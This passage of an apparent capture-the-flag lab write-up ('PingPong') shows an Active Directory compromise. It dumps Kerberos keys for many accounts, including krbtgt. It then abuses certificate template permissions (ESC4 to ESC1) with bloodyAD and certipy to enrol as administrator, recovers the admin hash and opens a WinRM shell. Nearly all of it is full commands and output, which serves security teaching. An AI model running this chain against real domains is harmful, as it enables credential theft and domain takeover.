PING$:1103:aad3b435b51404eeaad3b435b51404ee:aa6708250d360d272504149322da4811:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:eb76ed05ee09e812ac2b1328f5b846afeafe69f9a1ba13f94f50ab3d8d524559
Administrator:aes128-cts-hmac-sha1-96:3ca116fdd0d280d751be4efee3eeea7b
Administrator:des-cbc-md5:25ab7c5498ef6df1
krbtgt:aes256-cts-hmac-sha1-96:6282e2af4ca8f5ca935f84d03b486f2e6cc2a9b5c87fb0637a4449a44a8cd5f8
krbtgt:aes128-cts-hmac-sha1-96:f1dc39ca727289c857163fb606b5aa41
krbtgt:des-cbc-md5:6702c7679d2949ef
C.Carlssen:aes256-cts-hmac-sha1-96:1fc4a69c646ad7fe6537eedf7d08e55c93143cf4dd32ec1d27fcd9d007cb78ba
C.Carlssen:aes128-cts-hmac-sha1-96:69ba981c227f43ae62ce4ce3f60389f4
C.Carlssen:des-cbc-md5:648c5e25761973c7
M.Sun:aes256-cts-hmac-sha1-96:653c8cb750f25f9d74c0477616e542d5430cf6bee994b50161cf5d52f3bedfd0
M.Sun:aes128-cts-hmac-sha1-96:8f07ec02fc56a32150d23fd0dbc353a3
M.Sun:des-cbc-md5:105ea16e20762aa2
Z.Zhen:aes256-cts-hmac-sha1-96:208f13a06970095f1edd7942478afd6d34f3b3ccddcae627fdfc00c1b22502b8
Z.Zhen:aes128-cts-hmac-sha1-96:b89193e73905053e95fb2ad3b340cfdb
Z.Zhen:des-cbc-md5:1c8a257962dccdb5
A.Pearson:aes256-cts-hmac-sha1-96:537543f5f783db4a10f4df73e87ec7df9c692df7d970e3ee4be08c76fa53d5e7
A.Pearson:aes128-cts-hmac-sha1-96:a3a9b0fa5a8dab39c2971bab470386a7
A.Pearson:des-cbc-md5:3becd6ae4a26bf89
P.Sanchez:aes256-cts-hmac-sha1-96:12fb2b9eb168304707d6ef260269445089928f2861a8f58e54fea85e9ab5309e
P.Sanchez:aes128-cts-hmac-sha1-96:b0f0baa47311cee88ca2b52b4e8ceb49
P.Sanchez:des-cbc-md5:83dc2cc7fb5dfb57
H.Gordon:aes256-cts-hmac-sha1-96:f540010f801f234d6e1373e5a628184bf658f87f8ac510ad772300d883b300a0
H.Gordon:aes128-cts-hmac-sha1-96:24977a9c20ff0ae29914f4f882d9b0db
H.Gordon:des-cbc-md5:1a7af2c83d46e9cd
P.Reiner:aes256-cts-hmac-sha1-96:558139b55509c8a6fefe5f493f7a316cd6ab23b6eb1770c4a81934f25b6b700d
P.Reiner:aes128-cts-hmac-sha1-96:3e6a72a9be1789fd6ea0b8b9b3306c19
P.Reiner:des-cbc-md5:d5bad657b55132df
C.Adam:aes256-cts-hmac-sha1-96:647d77f0b0b0ebd22689a316339a4242044556182e3fb3c2b7bc5ffc29b1b8c4
C.Adam:aes128-cts-hmac-sha1-96:e550f93fa28e7d7196d98534c1a787ea
C.Adam:des-cbc-md5:806dc84034e6dcef
R.Rupert:aes256-cts-hmac-sha1-96:c0dfecbe5140831b99750a5c68f3ea55e3474d15caa3cc684c9a5c0be8fc4eab
R.Rupert:aes128-cts-hmac-sha1-96:e034d0c375a79fa55f36bad49760fabf
R.Rupert:des-cbc-md5:9dbca10268fddc07
svc_sql:aes256-cts-hmac-sha1-96:04268c99f2fa7c1494eb690f151dbca811659fbb2f91507af68d14ea767299a4
svc_sql:aes128-cts-hmac-sha1-96:e2823bb8675e717c06220991e69ac1b6
svc_sql:des-cbc-md5:1c3bbf5145863858
svc_print:aes256-cts-hmac-sha1-96:f9bd97d0d297630c1b1e85dd2a94a827332e2328d74141a6bafa0aa00aec0544
svc_print:aes128-cts-hmac-sha1-96:9b87341cfde9d6f5832be8fc6718126f
svc_print:des-cbc-md5:765b3434f7e9312c
svc_ldap:aes256-cts-hmac-sha1-96:cfad16d6a69c32b7a78a203485f740d132fb8713d1477d81162eac62ced1bf0b
svc_ldap:aes128-cts-hmac-sha1-96:17b3dbc9341f30adf89d67285bc5cb88
svc_ldap:des-cbc-md5:5792c71945c80bd9
R.Martinelli:aes256-cts-hmac-sha1-96:61e48d17cfe9507a3095dfb84b218a4b803aa0984b123e432bc2a40fc5f7fe98
R.Martinelli:aes128-cts-hmac-sha1-96:14f94b4b3deaabde802460945a2079e9
R.Martinelli:des-cbc-md5:8c437f1f578f3b3b
DC2$:aes256-cts-hmac-sha1-96:486c88bea5be139e8a271864ac2ff0216d7ccb003b5eb61f2976071490515848
DC2$:aes128-cts-hmac-sha1-96:debc5c93eb20fca6eb01887a5f2104a8
DC2$:des-cbc-md5:16abe5405d2f51ef
Pong_gMSA$:aes256-cts-hmac-sha1-96:ed1300b86ded714afc64d407a404617a49d5a605840d28d2da420de3614182d5
Pong_gMSA$:aes128-cts-hmac-sha1-96:a4a9bf813de3dcf13e4b733d9c38cac9
Pong_gMSA$:des-cbc-md5:e92010da839d5140
PING$:aes256-cts-hmac-sha1-96:5c0ab9db5bd8839dce699aa95ca9bf556c7c1ee501cc78a0332f9fa0cc069a39
PING$:aes128-cts-hmac-sha1-96:aafb723993d4187d3f0fd7a019c77b9a
PING$:des-cbc-md5:34aebfdc976ef1a8
[*] Cleaning up... 
[*] Stopping service RemoteRegistry
[-] SCMR SessionError: code: 0x41b - ERROR_DEPENDENT_SERVICES_RUNNING - A stop control has been sent to a service that other running services are dependent on.
[*] Cleaning up... 
[*] Stopping service RemoteRegistry
Exception ignored while calling deallocator <function Registry.__del__ at 0x7f2c7dc26140>:
Traceback (most recent call last):
  File "/usr/lib/python3/dist-packages/impacket/winregistry.py", line 172, in __del__
  File "/usr/lib/python3/dist-packages/impacket/winregistry.py", line 169, in close
  File "/usr/lib/python3/dist-packages/impacket/examples/secretsdump.py", line 409, in close
  File "/usr/lib/python3/dist-packages/impacket/smbconnection.py", line 633, in closeFile
  File "/usr/lib/python3/dist-packages/impacket/smb3.py", line 1357, in close
  File "/usr/lib/python3/dist-packages/impacket/smb3.py", line 474, in sendSMB
  File "/usr/lib/python3/dist-packages/impacket/smb3.py", line 443, in signSMB
  File "/usr/lib/python3/dist-packages/impacket/crypto.py", line 150, in AES_CMAC
  File "/usr/lib/python3/dist-packages/Cryptodome/Cipher/AES.py", line 228, in new
KeyError: 'Cryptodome.Cipher.AES'
Exception ignored while calling deallocator <function Registry.__del__ at 0x7f2c7dc26140>:
Traceback (most recent call last):
  File "/usr/lib/python3/dist-packages/impacket/winregistry.py", line 172, in __del__
  File "/usr/lib/python3/dist-packages/impacket/winregistry.py", line 169, in close
  File "/usr/lib/python3/dist-packages/impacket/examples/secretsdump.py", line 409, in close
  File "/usr/lib/python3/dist-packages/impacket/smbconnection.py", line 633, in closeFile
  File "/usr/lib/python3/dist-packages/impacket/smb3.py", line 1357, in close
  File "/usr/lib/python3/dist-packages/impacket/smb3.py", line 474, in sendSMB
  File "/usr/lib/python3/dist-packages/impacket/smb3.py", line 443, in signSMB
  File "/usr/lib/python3/dist-packages/impacket/crypto.py", line 150, in AES_CMAC
  File "/usr/lib/python3/dist-packages/Cryptodome/Cipher/AES.py", line 228, in new
KeyError: 'Cryptodome.Cipher.AES'
```

Now we can map the cross-domain attack using bloodhound
![PingPong screenshot 08](../../assets/images/pingpong-08.png)

first we need to request an TGT using the aes256 key from the Dumping and we can export the ticket
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ impacket-getTGT -aesKey '61e48d17cfe9507a3095dfb84b218a4b803aa0984b123e432bc2a40fc5f7fe98' -dc-ip 192.168.2.2 pong.htb/R.Martinelli
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Saving ticket in R.Martinelli.ccache

┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ export KRB5CCNAME=/home/penguin/OSCP/PingPong/R.Martinelli.ccache

┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ klist
Ticket cache: FILE:/home/penguin/OSCP/PingPong/R.Martinelli.ccache
Default principal: R.Martinelli@PONG.HTB

Valid starting     Expires            Service principal
11/23/26 12:01:53  11/23/26 22:01:53  krbtgt/PONG.HTB@PONG.HTB
        renew until 11/24/26 12:01:52
```

then we can double check hte ESC4 esclation we need the template name which we can ediit
![PingPong screenshot 09](../../assets/images/pingpong-09.png)
we can set the owner we can use `SID` of the `martinelli` 
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ bloodyAD --host dc1.ping.htb -d ping.htb -u 'R.Martinelli@pong.htb' -k set owner 'CN=SmartCardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb' 'S-1-5-21-2410575906-3092493790-2123333151-1124'

[+] Old owner S-1-5-21-750635624-2058721901-1932338391-500 is now replaced by S-1-5-21-2410575906-3092493790-2123333151-1124 on CN=SmartCardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb
```
Granting GenericAll to the `c.roberts`
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ bloodyAD --host dc1.ping.htb -d ping.htb -u 'R.Martinelli@pong.htb' -k add genericAll  'CN=SmartCardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb' 'c.roberts'
/usr/lib/python3/dist-packages/bloodyAD/network/ldap.py:640: SyntaxWarning: 'return' in a 'finally' block
  return search_results
/usr/lib/python3/dist-packages/bloodyAD/network/ldap.py:694: SyntaxWarning: 'return' in a 'finally' block
  return search_result
[+] c.roberts has now GenericAll on CN=SmartCardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb

```

we can verifiy and we can see the `SID` of the user
```bash

┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ bloodyAD --host dc1.ping.htb -d ping.htb -u 'R.Martinelli@pong.htb' -k
get object 'CN=SmartCardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb'  --attr nTSecurityDescriptor --resolve-sd

distinguishedName: CN=SmartCardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb
nTSecurityDescriptor.Owner: S-1-5-21-2410575906-3092493790-2123333151-1124
nTSecurityDescriptor.Control: DACL_AUTO_INHERITED|DACL_PRESENT|DACL_PROTECTED|SACL_AUTO_INHERITED|SACL_PROTECTED|SELF_RELATIVE
nTSecurityDescriptor.ACL.0.Type: == ALLOWED_OBJECT ==
nTSecurityDescriptor.ACL.0.Trustee: Domain Admins; Enterprise Admins
nTSecurityDescriptor.ACL.0.Right: CONTROL_ACCESS|WRITE_PROP|READ_PROP
nTSecurityDescriptor.ACL.0.ObjectType: Certificate-Enrollment
nTSecurityDescriptor.ACL.1.Type: == ALLOWED ==
nTSecurityDescriptor.ACL.1.Trustee: CA Managers
nTSecurityDescriptor.ACL.1.Right: WRITE_OWNER|WRITE_DACL|GENERIC_EXECUTE|WRITE_PROP|READ_PROP
nTSecurityDescriptor.ACL.1.ObjectType: Self
nTSecurityDescriptor.ACL.2.Type: == ALLOWED ==
nTSecurityDescriptor.ACL.2.Trustee: Administrator; Domain Admins; Enterprise Admins
nTSecurityDescriptor.ACL.2.Right: WRITE_OWNER|WRITE_DACL|GENERIC_READ|DELETE|DELETE_TREE|WRITE_PROP|WRITE_VALIDATED|DELETE_CHILD|CREATE_CHILD
nTSecurityDescriptor.ACL.2.ObjectType: Self
nTSecurityDescriptor.ACL.3.Type: == ALLOWED ==
nTSecurityDescriptor.ACL.3.Trustee: C.Roberts; S-1-5-21-2410575906-3092493790-2123333151-1124
nTSecurityDescriptor.ACL.3.Right: GENERIC_ALL
nTSecurityDescriptor.ACL.3.ObjectType: Self
nTSecurityDescriptor.ACL.3.Flags: CONTAINER_INHERIT; OBJECT_INHERIT
nTSecurityDescriptor.ACL.4.Type: == ALLOWED ==
nTSecurityDescriptor.ACL.4.Trustee: AUTHENTICATED_USERS
nTSecurityDescriptor.ACL.4.Right: GENERIC_READ
nTSecurityDescriptor.ACL.4.ObjectType: Self

```

then we can generate a new `TGT` for the user `r.roberts` after export the ticket
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ nxc smb 10.129.245.56 -u 'c.roberts' -p 'AssumedBreach123' -k --generate-tgt /home/penguin/OSCP/PingPong/c.roberts
SMB         10.129.245.56   445    dc1              [*]  x64 (name:dc1) (domain:ping.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         10.129.245.56   445    dc1              [+] ping.htb\c.roberts:AssumedBreach123 
SMB         10.129.245.56   445    dc1              [+] TGT saved to: /home/penguin/OSCP/PingPong/c.roberts.ccache
SMB         10.129.245.56   445    dc1              [+] Run the following command to use the TGT: export KRB5CCNAME=/home/penguin/OSCP/PingPong/c.roberts.ccache

┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ export KRB5CCNAME=/home/penguin/OSCP/PingPong/c.roberts.ccache

┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ klist
Ticket cache: FILE:/home/penguin/OSCP/PingPong/c.roberts.ccache
Default principal: c.roberts@PING.HTB

Valid starting     Expires            Service principal
11/23/26 12:38:13  11/23/26 22:38:13  krbtgt/PING.HTB@PING.HTB
        renew until 11/24/26 12:38:12
```

we can use certipy to overwrite the configuration of the certificate template to make it vulnerable to ESC1

```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ certipy-ad template -u 'c.roberts@ping.htb' -k -no-pass -dc-ip 10.129.245.56 -dc-host dc1.ping.htb -target dc1.ping.htb -template 'SmartCardAuthentication' -save-configuration SmartCardAuth.backup.json
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Saving current configuration to 'SmartCardAuth.backup.json'
[*] Wrote current configuration for 'SmartCardAuthentication' to 'SmartCardAuth.backup.json'
```

> -save-old parameter is for saving the old-template

then we can appy ESC1 config
```bash
└─$ certipy-ad template -u 'c.roberts@ping.htb' -k -no-pass -dc-ip 10.129.245.56 -dc-host dc1.ping.htb -target dc1.ping.htb -template 'SmartCardAuthentication' -write-default-configuration 
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Saving current configuration to 'SmartcardAuthentication.json'
[*] Wrote current configuration for 'SmartCardAuthentication' to 'SmartcardAuthentication.json'
[*] Updating certificate template 'SmartcardAuthentication'
[*] Replacing:
[*]     nTSecurityDescriptor: b'\x01\x00\x04\x9c0\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x14\x00\x00\x00\x02\x00\x1c\x00\x01\x00\x00\x00\x00\x00\x14\x00\xff\x01\x0f\x00\x01\x01\x00\x00\x00\x00\x00\x05\x0b\x00\x00\x00\x01\x01\x00\x00\x00\x00\x00\x05\x0b\x00\x00\x00'
[*]     flags: 66104
[*]     pKIDefaultKeySpec: 2
[*]     pKIKeyUsage: b'\x86\x00'
[*]     pKIMaxIssuingDepth: -1
[*]     pKICriticalExtensions: ['2.5.29.19', '2.5.29.15']
[*]     pKIExpirationPeriod: b'\x00@9\x87.\xe1\xfe\xff'
[*]     pKIExtendedKeyUsage: ['1.3.6.1.5.5.7.3.2']
[*]     pKIDefaultCSPs: ['2,Microsoft Base Cryptographic Provider v1.0', '1,Microsoft Enhanced Cryptographic Provider v1.0']
[*]     msPKI-Enrollment-Flag: 0
[*]     msPKI-Private-Key-Flag: 16
[*]     msPKI-Certificate-Name-Flag: 1
[*]     msPKI-Certificate-Application-Policy: ['1.3.6.1.5.5.7.3.2']
Are you sure you want to apply these changes to 'SmartcardAuthentication'? (y/N): y
[*] Successfully updated 'SmartcardAuthentication'
```
then enroll as administrator
```bash
┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ certipy-ad req -u 'c.roberts@ping.htb' -k -no-pass -dc-ip 10.129.245.56 -dc-host dc1.ping.htb -target dc1.ping.htb -ca 'ping-DC1-CA' -template 'SmartCardAuthentication' -upn 'administrator@ping.htb' -sid S-1-5-21-750635624-2058721901-1932338391-500
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 20
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@ping.htb'
[*] Certificate object SID is 'S-1-5-21-750635624-2058721901-1932338391-500'
[*] Saving certificate and private key to 'administrator.pfx'
File 'administrator.pfx' already exists. Overwrite? (y/n - saying no will save with a unique filename): y
[*] Wrote certificate and private key to 'administrator.pfx'
```
 PKINIT authenticattion which grants us the TGT
 ```bash
 ┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.245.56 -domain ping.htb
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@ping.htb'
[*]     SAN URL SID: 'S-1-5-21-750635624-2058721901-1932338391-500'
[*]     Security Extension SID: 'S-1-5-21-750635624-2058721901-1932338391-500'
[*] Using principal: 'administrator@ping.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@ping.htb': aad3b435b51404eeaad3b435b51404ee:63905deb12b527aadfdbc26d3f423eff
 ```
 
 then we can export the ticket and access the winrm with the ticket
 ```bash
 ┌──(penguin㉿0X0F)-[~/OSCP/PingPong]
└─$ evil-winrm-py -i dc1.ping.htb -k
          _ _            _                             
  _____ _(_| |_____ __ _(_)_ _  _ _ _ __ ___ _ __ _  _ 
 / -_\ V | | |___\ V  V | | ' \| '_| '  |___| '_ | || |
 \___|\_/|_|_|    \_/\_/|_|_||_|_| |_|_|_|  | .__/\_, |
                                            |_|   |__/  v1.7.0

[*] Connecting to 'dc1.ping.htb:5985' as 'administrator@PING.HTB'
evil-winrm-py PS C:\Users\Administrator\Documents> cd ..
cdevil-winrm-py PS C:\Users\Administrator> cd Desktop
evil-winrm-py PS C:\Users\Administrator\Desktop> cat root.txt
0261dcbf86f2eec1343812bb9f398b7b
 ```


 ![PingPong screenshot 10](../../assets/images/pingpong-10.png)